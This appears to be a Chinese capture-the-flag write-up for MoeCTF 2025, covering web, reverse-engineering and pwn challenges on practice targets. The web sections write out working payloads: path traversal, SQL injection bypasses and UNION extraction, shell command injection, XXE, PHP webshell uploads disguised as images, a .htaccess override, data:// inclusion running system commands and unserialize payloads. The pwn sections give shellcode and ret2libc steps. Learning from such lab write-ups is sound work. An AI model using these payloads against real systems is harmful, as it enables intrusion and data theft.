![](./images/281.webp)

jU92itArJr2pe04Em6HF_tik

小说没啥，就展示了一下代码

## 05 第五章 打上门来！

![](./images/282.webp)

![](./images/283.webp)

破阵之机，寻得根目录

![](./images/284.webp)

谁家赛博本源

根据这个提示，在文件目录穿梭的技法，锁定的是目录遍历漏洞，[链接](https://blog.csdn.net/angry_program/article/details/107855078)

![](./images/285.webp)

原理如下

![](./images/286.webp)

> ![](./images/287.webp)
>
> 看见所有的目录了，每一行信息如下
>
> ![](./images/288.webp)
>
> x不代表没有密码，而是代表着密码在../../../etc/shadow
>
> ![](./images/289.webp)
>
> **这边每个字段意义是——用户名：加密密码：最后一次修改时间：最小修改时间间隔：密码有效期：密码需要变更前的警告天数：密码过期后的宽限时间：账号失效时间：保留字段**
>
> ![](./images/290.webp)

当然了，这题用不到那么多东西，这题只需要我们退回到上级目录即可

![](./images/291.webp)

马上就看见个flag文件夹

![](./images/292.webp)

这就有了

moectf{@LI-1NPuT_I5-MaIiC1Ou52c17d18d}

![](./images/293.webp)

![](./images/294.webp)

## 06 第六章 藏经禁制？玄机初探！

![](./images/295.webp)

这不数据库的sql注入吗（）

![](./images/296.webp)

![](./images/297.webp)

看这大阵，所以这个是这样子传输的，就是个sql注入题

![](./images/298.webp)

输入万能密码

username=’=’&password=’=’

后端的程序大概如下：

string sql = select * from users where username = ‘input_username’ and password = ‘input_password’;

我的输出会让这个变成：

string sql = select * from users where username = ‘’=’’ and password = ‘’=’’;

其中的`''=''`返回`1`

即`username=True and password=True`，即可绕过。

![](./images/299.webp)

moectf{W31cOM3_To-sQI_InjECtiOnl168a28fe}

![](./images/300.webp)

![](./images/301.webp)

也是让这个恒等，但步骤显然不是我这样子，做题还是要先探查再去看，不是盲目去做

## 07 第七章 灵蛛探穴与阴阳双生符

![](./images/302.webp)

这个文件。。有点眼熟啊，是不是robots.txt啊

欸不让我去/flag.php

![](./images/303.webp)

那我们手动上这个，发现这样子的php文件

![](./images/304.webp)

其实就是要两个具有相同 MD5 哈希的不同字符串

/flag.php?a=d131dd02c5e6eec4693d9a0698aff95c2fcab58712467eab4004583eb8fb7f8955ad340609f4b30283e488832571415a085125e8f7cdc99fd91dbdf280373c5bd8823e3156348f5bae6dacd436c919c6dd53e2b487da03fd02396306d248cda0e99f33420f577ee8ce54b67080a80d1ec69821bcb6a8839396f9652b6ff72a70&b=d131dd02c5e6eec4693d9a0698aff95c2fcab50712467eab4004583eb8fb7f8955ad340609f4b30283e4888325f1415a085125e8f7cdc99fd91dbd7280373c5bd8823e3156348f5bae6dacd436c919c6dd53e23487da03fd02396306d248cda0e99f33420f577ee8ce54b67080280d1ec69821bcb6a8839396f965ab6ff72a70

我辛辛苦苦找的md5一样的值竟然不行，或许是太长了，试试看绕过吧

![](./images/305.webp)

![](./images/306.webp)

可以试试看0e绕过，一下就成功了

![](./images/307.webp)

moectf{md5-Is_not_SafE!l292f0e0dcfb}

![](./images/308.webp)

![](./images/309.webp)

还真是（）

## 08 第八章 天衍真言，星图显圣

![](./images/310.webp)

看起来还是sql注入，估计是过滤加上了

果然之前的不行了

先进行模糊测试

![](./images/311.webp)

似乎都能通过？

![](./images/312.webp)

提示是都要这仨的精髓

这里我想尝试看看列数但是这边毫无回显啊

![](./images/313.webp)

但是输入经典 ‘ OR 1=1 – 或者是上一题的==这种万能钥匙，成功进入了管理者页面，回显正常

现在应该试试看可查询的属性列了

![](./images/314.webp)

![](./images/315.webp)

尝试了多次后发现得这样子构造，需要/*!BY*/来替代空格

需要#替代–+

联合构造永真环境

最后测试出这个列数为2

那我们直接输入’ UNION SELECT null,null#验证一下

![](./images/316.webp)

没问题的

下一步确认回显位置

‘ UNION SELECT ‘test1’,’test2’#

输入后如下，确认位置在第一个

![](./images/317.webp)

因此我们输入’ UNION SELECT @@version,database()

直接输出数据库版本

![](./images/318.webp)

‘ UNION SELECT table_name,table_schema FROM information_schema.tables WHERE table_schema = database() LIMIT 0,1#

要找列肯定是去information_schema库

![](./images/319.webp)

输入直接welcome flag了，关键表名为flag

‘ UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_name = ‘flag’ LIMIT 0,1#

提取一下列名

![](./images/320.webp)

所以列名为value

都知道了呗，表名flag，列名value

‘ UNION SELECT value, null FROM flag#

直接搜，注意value要在一列的位置

![](./images/321.webp)

解得flag

moectf{UnIOn_Bas3d-sq1i-fTW1!d4719196}

![](./images/322.webp)

![](./images/323.webp)

？为什么是二五，我试出来是1啊，奇了怪了，算了算了

web就这样子ak啦，还有很多要学的，这个真的很好玩

## 09 第九章 星墟禁制·天机问路

![](./images/324.webp)

![](./images/325.webp)

输入星域真名就好了

![](./images/326.webp)

尝试直接ls /失败

但是尝试; ls /成功了

这说明了命令注入漏洞存在（；被识别为命令分隔符），那我们也是确认了空格和；的可用性

![](./images/327.webp)

只是没有看见flag的痕迹，再找找看

实在是在各种路径都没找到

所以我们只能直接全局搜索了; find / -name ‘*flag*‘ 2>/dev/null

![](./images/328.webp)

没找到可用文件，cat得到的都是没效果的内容

说明不存在以flag命名的文件，我们换一个思路，搜索看看环境变量里是否存在

;env | grep -i flag

列出含有flag的环境变量

![](./images/329.webp)

成功找到flag，这说明很多时候flag也会藏在环境变量中

![](./images/330.webp)

CszFiOPw1kDQoKB_hS6@Do^n

![](./images/331.webp)

## 10 第十章 天机符阵

![](./images/332.webp)

省流也是够省了

直接输入ls，提示报错

![](./images/333.webp)

说明我必须传入合法的xml格式内容

![](./images/334.webp)

注意XML的语法规则

在几次失败尝试后逐渐摸清了应该是<契约><阵枢>/flag.txt;</阵枢><解析>cat</解析></契约>的类型

但是一直不出来，似乎这条路被过滤了

![](./images/335.webp)

在尝试了各种绕过后最后确认了这题需要使用外部攻击，利用XML外部实体声明得到flag

![](./images/336.webp)

![](./images/337.webp)

我想主要还是因为有配置，解析器会加载外部实体，如果没有的话估计不行

我们来看revenge

## 10 第十章 天机符阵_revenge

![](./images/338.webp)

![](./images/339.webp)

果然前边的不让用了

可能只是在别的地方？过滤一下数据流看看flag.txt的绝对地址

![](./images/340.webp)

直接就出来了，这说明这题依旧没有屏蔽外部实体

![](./images/341.webp)

0mzKObH~eIodVLbwF9921DTT

![](./images/342.webp)

果然啊，这题就是有天道护盾，所以只能用外部实体符强行嵌入

而且这个版本也能工作，说明`/flag.txt`文件的内容不包含任何特殊字符

这题还是XXE漏洞啊

安全建议如下：

![](./images/343.webp)

## 11 第十一章 千机变·破妄之眼

![](./images/344.webp)

省流已经写的很清楚了

但是五种怎么说也有120种排列，单靠手打显然不可能，更何况参数名还要等于参数值

所以我们编写脚本，将120种参数传入

![](./images/345.webp)

在遍历后成功发现了正确的输出

![](./images/346.webp)

但是这个参数时刻都在变化，并不是找到后就可进入的

寻得正确参数，再以虚空穿行之法，穿越层层禁制，直抵阵眼核心。

需要虚空穿行一下

我们在查出来后直接访问flag.php即可

![](./images/347.webp)

失败了

尝试直接访问网址，访问到了find.php

![](./images/348.webp)

![](./images/349.webp)

然后就被嘲讽了

看不见，那试试看能不能靠编码出

![](./images/350.webp)

尝试用base64输出

![](./images/351.webp)

直接就有了，看这老弟

moectf{79bc1e24-caea-3a27-f57d-1c9f376d53a5}

![](./images/352.webp)

W3WOVC8XU1v_189G0dINixcb

## 12 第十二章 玉魄玄关·破妄

![](./images/353.webp)

这省流越来越精简了，蚁剑简单啊

![](./images/354.webp)

可以看到连接密码是cmd，直接蚁剑吧

![](./images/355.webp)

找半天找不到，试试看直接命令行搜吧

![](./images/356.webp)

结果压根就没有叫flag的文件啊

也有可能存在环境变量里

![](./images/357.webp)

找到了，flag

![](./images/358.webp)

其实就是说这个moectf的flag在环境变量而已

## 13 第十三章 通幽关·灵纹诡影

![](./images/359.webp)

这边给的提示很多，已经把要求都说完了

![](./images/360.webp)

只要满足这些即可，我们随便搞一个jpg文件然后在文件尾加上一句话木马看看

![](./images/361.webp)

反正只看前边的六个十六进制

我们可以直接上传php，反正也没过滤，伪装一下就行了，进去改成说这玩意是jpg

蚁剑连接后即可得到flag

![](./images/362.webp)

![](./images/363.webp)

就是把php文件伪装成jpg文件上传即可

## 14 第十四章 御神关·补天玉碑

![](./images/364.webp)

![](./images/365.webp)

御神关同样是文件上传漏洞来的

但是在这边过滤了很多邪道术法

考虑到题目的提示，我们可以找找看有什么apache特殊文件

![](./images/366.webp)

搜索后可以找到这个.htaccess文件

![](./images/367.webp)

这边可以参考我在nssctf遇到的题目，直接上传这个文件，然后让所有的文件都是用php解析，再上传php一句木马伪装的文件即可

![](./images/368.png)

![](./images/369.webp)

OK先上传这个

![](./images/370.webp)

然后上传伪装的php一句话木马

![](./images/371.webp)

接下来蚁剑连接即可

![](./images/372.webp)

![](./images/373.webp)

![](./images/374.webp)

答案是这样子的

## 15 第十五章 归真关·竞时净魔

![](./images/375.webp)

这边倒是没给什么提示

![](./images/376.webp)

还是一样的传.jpg/.png/.gif文件漏洞

但是会进行重命名净化不太明白是什么意思

## 16 第十六章 昆仑星途

![](./images/377.webp)

php error_reporting(0);
highlight_file(__FILE__);
include($_GET['file'] . ".php");
![](2025MoeCTF/1758356142126-58ea4688-1317-46cc-94da-4d629ec224d8.png)
代码很少，一条条看
首先是error_reporting(0);意味着就算发生错误了也不会有任何的回显报错
然后是`highlight_file(__FILE__);`：高亮显示当前文件的源代码（即这个脚本本身）。当你直接访问该脚本时，会看到其源代码
最后是include($_GET['file'] . ".php");从`file`GET参数中获取值，并自动附加`.php`扩展名，然后尝试包含（include）该文件。例如，如果`file=flag`，则实际包含的文件是`flag.php`。
所以一个问题是如果flag不是在.php文件里，会被强行加上.php的后缀，如何绕过
另一个问题就是如何避免其被highlight_file执行
既然这样子写了，那很有可能就确实不是.php文件结尾的了，因此我们不能使用`php://filter`方法，因为我们是永远无法定位到具体路径的，就算用../遍历，也会面临最后变成.txt.php的问题，从而定位不到具体路径，而无法提取
![](2025MoeCTF/1758359081575-c40631e0-e551-45a9-acd1-3aa1a0f50704.png)
因此这边解决第一个问题我们只能使用data://方法
而避免highlight执行我们可以利用base64绕过，也可以利用<?php system('');?

包裹执行system命令

?file=data://text/plain,php system('ls /');?

![](./images/378.webp)

成功读到flag所在文件

cat /flag-1pZ2J0vNMvyuId8a8wmMF3BsWXeCao.txt

![](./images/379.webp)

得到flag

![](./images/380.webp)

而在答案中则是利用的base64绕过，其实是一样的，只是base64输出php system('cat /flag'); ?

## 17 第十七章 星骸迷阵·神念重构

![](./images/381.webp)

![](./images/382.webp)

开始返璞归真没有外壳了

上来还是经典highlight_file(**File**)，当你直接访问该脚本时，会看到其源代码

接下来是类A，有一个公共元素$a，然后定义了一个魔术方法__destruct，当销毁时会自动调用，执行$a中包含的字符串

后边是反序列化，看有没有参数a，有就直接用unserialize函数

我们构造一下payload

我们说有一个对象，类名为A，长度为1

然后再描述一下这个A，就说其为字符串，属性值为phpinfo（）；看看

a=O:1:”A”:1:{s:1:”a”;s:10:”phpinfo();”;}

直接就出了

![](./images/383.webp)

moectf{db332f2c-cb7a-edc1-a671-e8dd883a7bdc}

## 18 第十八章 万卷诡阁·功法连环

![](./images/384.webp)

![](./images/385.webp)

其实和上边那题差不多

这边代码会检查是否存在GET函数person，如果存在就对其调用unserialize（）函数，这边反序列化了输入且无过滤

而PersonA定义了wakeup函数，会在被反序列化之后自动调用，执行$this->name->work()

如果这边我们能控制PersonA的$name属性，使其成为一个PersonB对象，那么我们实际上调用的就是PersonB的work函数了

这边work函数还有eval函数

所以我们应该想办法构造PersonB的$name属性，然后通过eval（）函数执行

# Reverse

## 逆向工程入门指北

![](./images/386.webp)

![](./images/387.webp)

第一题打开还有教程呢，那我们直接听话ida打开就好

然后shift+f12：可以打开string窗口，一键找出所有的字符串，右击setup，还能对窗口的属性进行设置

![](./images/388.webp)

打开来就是一大串哇

直接crtl+f打开搜索栏，搜索flag

![](./images/389.webp)

![](./images/390.webp)

成功找到flag为：

moectf{open_your_IDA_and_start_reverse_engineering!!}

## upx

![](./images/391.webp)

![](./images/392.webp)

UPX是什么？是一个可执行文件的压缩工具，同时可以用于加壳

![](./images/393.webp)

加壳指的就是给那个程序执行前加了点步骤，防御

![](./images/394.webp)

先看看原来给的加没加壳

![](./images/395.webp)

下了个PEiD看看

那这边输入upx -d 1.exe我们直接对题目所给的exe进行脱壳，成功脱壳

![](./images/396.webp)

可以看见脱壳后文件都大了不少

原来的是放不进ida的，而现在能够放进去了

![](./images/397.webp)

看见这样子一串，我们肯定是要(char)v9[i] == v6[i]

这边输入字符串，会把我的输入放到buffer（包括我输入的回车），然后会遍历每一个字符，一个个放到v9[]去

接下来最后一个字符 v9[i] = Buffer[i] ^ Buffer[i+1] ^ 0x21 最后一个 v9[i] = Buffer[i] ^ 0x21

接着校验前 35 个字节：`(char)v9[i]` 必须逐个等于常量表 `v6[i]`

所以让 `(char)v9[i] == v6[i]` 的方法：把 `s[35]=0x0A` 当作已知，从 `i=34` 倒推 `s[i]=v6[i]^s[i+1]^0x21`，得到的 35 个字节是你的输入；最后按回车提交

那我们根据v6，直接写代码逆推即可

![](./images/398.webp)

正好v6[]就在上边

![](./images/399.webp)

果然是要考虑到换行边界的，最后得到flag为moectf{Y0u_c4n_unp4ck_It_vvith_upx}

## upx_revenge

![](./images/400.webp)

upx-d不让用了，但是手动脱壳看上去过于困难了

![](./images/401.webp)

猜测是不是改UPX了，好像很多题都这样

发现确实，多加了一个1，放到十六进制发现还有个0

那我们删一下

![](./images/402.webp)

![](./images/403.webp)

## ez3

![](./images/404.webp)

问我知不知道z3 solver，还真不知道，搜一下

![](./images/405.webp)

是一个求解器，可以用来做数学运算、综合性编程问题和逻辑题之类

![](./images/406.webp)

先在ida看看这个题目，发现输入后首先要求输入是42位长度

然后是要用moectf{}来包裹住这个flag

所以我们要reverse的就是中间那34个字节的东西

![](./images/407.webp)

而这些东西需要和check函数比对

那我们就去看看check函数

![](./images/408.webp)

check函数长成这样子

![](./images/409.webp)

是在进行一个遍历后选择异或的操作

![](./images/410.webp)

![](./images/411.webp)

当然需要和a[n33]比较，我们这边找到了a数组的内容

![](./images/412.webp)

![](./images/413.webp)

写得代码，根据数组a逆向，成功得到flag

（虽然我并没有用z3 solver，这玩意老是报错）

moectf{Y0u_Kn0w_z3_S0Iv3r_N0w_a1f2bdce4a9}

## base

![](./images/414.webp)

先die，看见是64位

![](./images/415.webp)

定位main函数

![](./images/416.webp)

就好了？就没了，好吧

moectf{Y0u_C4n_G00d_At_B45e64!!}

## speed

![](./images/417.webp)

先die

![](./images/418.webp)

好哦是64位，放到ida里

![](./images/419.webp)

定位一下main函数

似乎没东西，再看窗口Winmain

![](./images/420.webp)

能看见moe，蛮好的

有窗口函数，但是原来的文件打不开，试试看动态调试

![](./images/421.webp)

果然在这个地方出现了窗口，打开后结果如下：

![](./images/422.webp)

moectf{Just_dyn@mic_d3bugg1ng}

## catch

![](./images/423.webp)

先die然后ida64打开

![](./images/424.webp)

搜索后发现了flag藏在程序中

![](./images/425.webp)

一步步找我们就能找到flag如下，密文为geoi~~lq~~bcyUcyUkUlkaoUlfkmw

![](./images/426.webp)

![](./images/427.webp)

这边enc函数是在给这玩意与11异或，那咱直接把密文和11异或即可

![](./images/428.webp)

好算出来不对啊，我无语了

结果直接shift+f12就看见了个差不多的

![](./images/429.webp)

![](./images/430.webp)

rot13就出来了，flag就这个moectf{S4m3_Tr1ck_with_@flower_desuwa}

（其实是自己有一个算法，一直在变的，多动调几次就出来了）

## ezpy

![](./images/431.webp)

给的pyc文件，直接线上改成py文件看看

![](./images/432.webp)

反编译结果如上

阅读代码，会将输入和114514进行一个编码

而输出如果为wyomdp{I0e_Ux0G_zim}即正确

其实上边就是个凯撒而已，我们扔随波逐流都能出

![](./images/433.webp)

moectf{Y0u_Kn0W_pyc}

## flower

![](./images/434.webp)

这个在spc新生赛的时候就有略微了解过，说起来下边的maze题也是

我记得没错的话花指令就是存在一串垃圾指令，它与程序本身的功能无关，并不影响程序本身的逻辑，用来防御

![](./images/435.png)

搜索了一下看见这样子一串

但是这一次遇见的和之前的不一样，这个是可以反编译的花指令

这类花指令本身是正常的汇编指令，它们运行完后不会改变原来程序的堆栈，寄存器，但能起到干扰静态分析的作用，一般分为两种，一种是改变堆栈操作，另一种是利用call指令或Jmp指令增加执行流程复杂度。

这边找一下，找到_start函数出现问题

![](./images/436.webp)

检测到正的sp值了，堆栈指针不平衡

![](./images/437.webp)

存在以上问题

要进行栈调整，首先应选中进行调整的地址，并选择Edit▶Functions▶Change Stack Pointer

![](./images/438.webp)

改完之后发现问题仍然存在，似乎是_libc_start_main_impl处有问题

![](./images/439.webp)

确实报错了，检测到对const内存的写访问，输出可能是错误的

主要是这俩错误

![](./images/440.webp)

先把初始sp值改成0

![](./images/441.webp)

自动修复栈分析后长的都不一样了

（上边是之前做的，下边是培训完做的）

![](./images/442.webp)

咱导入Linux去

![](./images/443.webp)

来连上先

![](./images/444.webp)

定位main函数

![](./images/445.webp)

动态调试失败

分析主函数，似乎核心问题在于check和solve函数

check函数未发现异常，而solve函数似乎遭到了抵抗阻止反编译的进行

![](./images/446.webp)

![](./images/447.webp)

定位红色区域

![](./images/448.webp)

找花指令直接nop掉

![](./images/449.webp)

## A cup of tea

![](./images/450.webp)

正好今天学到tea加密啊，我们来看看moe的

![](./images/451.webp)

![](./images/452.webp)

定位到主要的函数

![](./images/453.webp)

找到key和密文

![](./images/454.webp)

定位到tea加密部分

直接改数字

![](./images/455.webp)

![](./images/456.webp)

moectf{h3r3_4_cuP_0f_734_f0R_y0U!!!!!!}

今天也是学的颇有成效

## Two cups of tea

![](./images/457.webp)

规范做默认

![](./images/458.webp)

![](./images/459.webp)

我们点开来看看tea加密部分

## Mazegame

![](./images/460.webp)

打开主函数

![](./images/461.webp)

可以看到这部分是迷宫四个方向会导致的结果

![](./images/462.webp)

而结果正在下边

大概解读如下：

![](./images/463.webp)

![](./images/464.png)

查字符串能看见大概迷宫

![](./images/465.png)

定位过去，这个v9数组应该就是具体的迷宫框架，结合尝试与迷宫四边肯定都是墙的常识

这边是1是墙，0是路

但是这个顺序不太对，我们让ai重新生成一份标准的迷宫图

![](./images/466.png)

大致就这样子，试试看能不能ai跑一条路出来，太长了眼睛要瞎掉了

![](./images/467.webp)

![](./images/468.webp)

![](./images/469.webp)

![](./images/470.webp)

![](./images/471.webp)

一开始想当然了，因为是左上角开始的，就想当然认为结尾应该是在右下角

![](./images/472.webp)

看上去很对，但是输入后显示未到终点

再次分析

![](./images/462.webp)

不应该忘了之前看见的这一个，因此我们可以确认答案在迷宫的第16行第33列的位置，这一个地方才是真正的终点（搞死人，也没个标识）

好在我们只需要修改位置即可

![](./images/473.webp)

![](./images/474.webp)

位置有点壮观

最后ida可以看到答案即为输入，因此答案就是moectf{ssddddwwddssddddssddssssddwwddwwddwwwwddddssssaassssaaaassaassaawwaawwwwaaaassddssaassddssssaaaassddddddwwwwddddssddddwwddwwaawwddddssssssssssssaaasssdddssssaassssaaaassaassaawwaawwwwaaaassddssaassddssssaaaassddddddwwwwddddssddddwwddwwaawwddddssssssssssssaaawawwwaassaawwaassaaaaaaaaaawwwwaassssssddddssssssdddddddddwwdddssddwwwdddsssdddddwwawwddddddddddddddddddddssddddddddwwwwawwwwwwwwdwwwwwwwwwwwaawwdwwwwwwwwwwdwwwwwwaaaasssssssssssssssssssssssssssssssssssssaaawwaaaaaaaaaaaaaaaaaaawwwddddddddwwddddddddddwwwawaawawwwwwwwwwwwwwddwwwwaassaawwaassaaaaaaaaaawwwwaawwddwwaawwdwwwdwwwwddddddddddssddddssssdsdssddssaassaaaawwaaaassssaaaaaawwddddwwwwaawwawaassdsssdd}（这太震撼了）

## ezandroid

![](./images/475.webp)

![](./images/476.webp)

APK软件，主要还是用雷电APP智能分析和jadx或许多一些

直接雷电打开

![](./images/477.webp)

敏感信息捕捉，直接给抓到了

![](./images/478.webp)

这一看就是base64的moectf

![](./images/479.webp)

直接就完成了，确实是ez

## ezandroid.pro

![](./images/480.webp)

问native层，先了解一下大致结构

![](./images/481.webp)

可以大概得知安卓有应用层、应用框架层、系统运行库层、硬件抽象层（HAL）和Linux内核层。其中，Native层主要位于系统运行库层和硬件抽象层

![](./images/482.webp)

![](./images/483.webp)

其职责主要就是运行本地的代码，来实现核心算法，后边再让java层调用这一层的函数，输出出去

## 2048_master_re

![](./images/484.webp)

这边和misc是同一个附件

我们放入ida看看

![](./images/485.webp)

搜索字符串就可以发现，这边藏着说我们找到了一些线索，但是不够解锁最深的秘密，而我们就是要找到这个秘密

双击进入加密函数sub_401C83

![](./images/486.webp)

可以看见这个block=的sub_401A81函数即为加密函数，四参数

![](./images/487.webp)

![](./images/488.webp)

再往里边看，这其实是一个XXTEA的加密

![](./images/489.webp)

![](./images/490.webp)

这边解密一下

![](./images/491.webp)

成功得到flag：moectf{@_N1c3_cup_0f_XXL_te4_1n_2O48}

# Pwn

终于敢写pwn题目了

## 0 二进制漏洞审计入门指北

![](./images/492.webp)

这边直接把附件放进虚拟机然后写一串代码就好了，代码都给了，不用大改

![](./images/493.webp)

先连接

![](./images/494.webp)

根据虚拟机网段配置wsrx

![](./images/495.webp)

直接就原来给的代码塞进去就是了

每一步写的很详细了

![](./images/496.webp)

这边send和sendline的区别主要在这

![](./images/497.webp)

这边直接与运行python即可得到flag

## 1 ez_u64

![](./images/498.webp)

![](./images/499.webp)

首先确定是64位系统，接着看一下如何解题

![](./images/500.webp)

查看main函数，只需要满足v1 = num即可执行system（/bin/sh）提权了，接下来就简单了，因此本题的问题只在于如何使v1=num

![](./images/501.webp)

这边我们是先连上环境

然后定位到Here这句话，相当于打断点

打过来之后马上提取后边八个字节的内容，输入到data里，因为后边是hint，是和我们输入对比的num，只要捕获并作为v1输入即可

后边构造payload再sendline

即提权成功

后边经典ls和cat即可

![](./images/502.webp)

moectf{US3Ful_tHlNg5-IN-pwNTOol52b463460}

## 1 find it

![](./images/503.webp)

![](./images/504.webp)

依旧是64位的内容

![](./images/505.webp)

可以理解一下fd先，文件描述符，对于Linux中一切都是文件，因此fd就相当于是每一个被打开文件的一个地址符

![](./images/506.webp)

我们默认fd0为stdin标准输入，fd1为stdout标准输出，fd2为stderr标准错误，而后边打开的每一个文件会自动领到3以后的数字作为自己的文件标识符

我们这边先看看内容

![](./images/507.webp)

这边我们来看主函数

上来先说自己把标准输出隐藏起来了，让我们去找他

这边可以看到，v3=dup(1)

也就是说fd=1被藏到了fd=3的地方

所以当问我们在哪里的时候我们应该回复的是3，如果回复1就会被close

接下来就问我们想看什么，会打开我们输入的那个file

这边我们输入flag就是了

一般由于fd012都被占用，这边新打开的文件应该是fd=3才对

但是刚刚把fd=1变成了fd=3，所以fd=1的地方是空着的，也就是说现在打开的这个flag在fd=1的地方

所以它问我们fd，我们输入1，如下

![](./images/508.webp)

成功得到flag

## 2 EZtext

![](./images/509.webp)

![](./images/510.webp)

先确定是64位的

![](./images/511.webp)

这边可以看到这一题是在考栈溢出

![](./images/512.png)

这边的v4是我们输入的，输入4+8就满了

![](./images/513.webp)

可以看到只要输入8个及以上就会填满栈，然后这边还有一个另一个read函数，可以输入8+8个，但是我们只能输入a1个内容，也就是说我们应该让a1大一点，超过16才是

![](./images/514.png)

所以我们一开始可以先输入个50，然后我们写入16个a即可完成栈溢出

![](./images/515.webp)

![](./images/516.webp)

我们还可以注意到左边有个treasure函数

![](./images/517.png)

我们/bin/sh的程序在这个地方

所以我们应该改地址改0x4011CD的位置

注意这边是64位程序啊，要用p64来封装

![](./images/518.webp)

就直接一步步下来先发50再发溢出再发/bin/sh地址即可

![](./images/519.webp)

得到flag

moectf{reTZt3Xt_iS-tHE-stArT_0f-rop18d3c395}

## 2 ezshellcode

![](./images/520.webp)

![](./images/521.webp)

这是一道没有system的题目

![](./images/522.webp)

> ~~这边一开始需要我们输入4，然后往下跳~~
>
> ![](./images/523.webp)
>
> ~~这边栈溢出成立，可以输入4096个但是输入0x10+8就溢出了~~

这边的重点是没有system函数，即我们必须直接通过系统调用得到/bin/sh提权

其实system(“/bin/sh”)底层是调用execve(“/bin/sh”,0,0)

我们需要通过pwntools的asm函数来汇编shellcode

pwntools有个强大的工具shellcraft，可以直接帮助我们生成shellcode

所以这一题就是需要我们编写汇编代码，直接调用 `execve`系统调用

![](./images/524.webp)

直接写大概长这样子（当然不长这样子了），太困难了，我们还是尝试使用shellcraft

![](./images/525.webp)

利用shellcraft可以方便很多shellcode = asm(shellcraft.sh())

![](./images/526.webp)

注意这题已经创建好了一个专门的shellcode区域

![](./images/527.webp)

用户的输入会填充到这里的，所以这题根本就不需要所谓的缓冲区溢出

![](./images/528.webp)

直接这样子就搞定了，刚刚卡住一直想利用栈溢出，但这题其实没有，在payload前这样子写只会妨碍shellcode执行

得解

![](./images/529.webp)

moectf{pOWErfUl-sHeL1cod3-Can_d0-ANythlNgbe879}

## 3 认识libc

![](./images/530.webp)

先看位数

![](./images/531.webp)

我发现moe很喜欢出64位的恶心人（）

会多一个libc文件，system我们在源文件找不到，只能在libc文件里找到

一般是我们只知道偏移地址，但是不知道基地址，通过puts可以得到它现在的地址，减去偏移地址便可得到基地址

![](./images/532.webp)

先看原来的pwn文件

![](./images/533.webp)

上来先到这边io.recvuntil(“> “)一下

可以看到这边存在栈溢出漏洞，我们可以填入0x100个内容，但是buf只能存储0x40+8个内容

![](./images/534.png)

padding=0x40+8

接下来我们直接

```
main = elf.symbols["main"]
puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]
```

当puts被调用时，puts_plt会把puts函数的地址储存在puts_got中，所以直接把puts_got作为puts_plt的参数使用，puts函数就会把自己的函数地址打印出来

main作为返回地址、得到puts的实际地址之后会重新开始操作

ROPgadget –binary “ret2libc” –only “pop|ret”

然后我们再确定一下pop rdi和ret地址，就可以开始构造第一个payload1了

![](./images/535.webp)

我去。。。问题在这边，这题做不出来的主要原因就是传不了参，但我现在只会传参，再学会儿吧

pop_rbp=0x40116d

ret=0x40101a

![](./images/536.webp)

好之后我们直接提取\x7f的前六位

puts = u64(p.recvuntil(“\x7f”)[-6:].ljust(8, b”\x00”))

基地址也能算出来了

然后system地址直接由基地址算出来

libc_base = puts - libc.dump(“puts”)

system = libc_base + libc.dump(“system”)

而/bin/sh其实题目自带了

![](./images/537.webp)

所以bin_sh=0x1D8678

![](./images/538.webp)

老实了，等学到rbp咋玩再说吧
